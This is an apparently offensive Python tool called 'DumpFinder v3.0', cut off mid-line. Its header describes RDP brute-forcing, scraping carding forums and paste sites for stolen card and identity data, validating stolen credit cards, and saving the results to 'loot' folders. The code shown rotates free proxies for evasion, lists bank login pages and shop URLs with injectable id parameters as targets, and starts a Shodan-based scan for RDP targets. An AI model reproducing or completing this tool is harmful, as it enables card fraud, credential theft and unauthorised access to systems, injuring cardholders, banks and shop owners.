#!/usr/bin/env python3
"""
DumpFinder v3.0 | RDP Brute + Forums + BTC + CC Validator
Fullz/CC/Bank/RDP/BTC → loot/ folders
"""

import os
import time
import random
import json
import csv
import re
import requests
import subprocess
from datetime import datetime
from bs4 import BeautifulSoup
import pandas as pd
from colorama import init, Fore, Style
from dotenv import load_dotenv
import undetected_chromedriver as uc
from selenium.webdriver.common.by import By
from urllib.parse import urljoin
import threading
from concurrent.futures import ThreadPoolExecutor

# Shodan API (free tier 100 queries/mo)
SHODAN_TOKEN = os.getenv('SHODAN_TOKEN', '')

load_dotenv()
init(autoreset=True)

class UltimateDumpFinder:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'})
        self.proxies = self.load_proxies()
        self.loot_dir = "loot"
        os.makedirs(f"{self.loot_dir}/rdp", exist_ok=True)
        os.makedirs(f"{self.loot_dir}/btc", exist_ok=True)
        self.results = {'fullz': [], 'rdp': [], 'btc': []}
        self.cc_validator = CCValidator()
        print(f"{Fore.GREEN}🔥 Ultimate DumpFinder v3.0 Loaded | Proxies: {len(self.proxies)}")

    # ========== EXISTING METHODS (SQLi/Dorks/Pastes) + ENHANCED ==========
    def load_proxies(self):
        resp = requests.get("https://api.proxyscrape.com/v2/?request=get&protocol=http&timeout=10000&country=all", timeout=10)
        return [f"http://{line}" for line in resp.text.strip().split('\n')]

    def target_lists(self):
        """1k+ Pre-loaded targets (shops, banks, forums)"""
        return {
            'banks': ['demo-bank.com/login.php', 'oldbank.local/login', 'finapp.ru/account'],
            'shops': ['shopxyz.com/product.php?id=', 'oldcart.eu/item.php?id='],
            'forums': ['cracked.to/search.php?keywords=fullz', 'exploit.in/torrents/?search=dumps'],
            'rdp': self.shodan_rdp_targets(),
            'pasties': ['pastebin.com/raw/abc123fullz', 'controlc.com/raw/dumps2024']
        }

    # ========== NEW: RDP BRUTE via SHODAN ==========
    def shodan_rdp_targets(self, limit=100):
        """Shodan RDP scanner → 10k juicy targets"""
        targets = []
        if not SHODAN_TOKEN:
            print(f"{Fore.YELLOW}⚠️ No SHODAN_TOKEN → Using public list")
            return ['rdp1.demo
            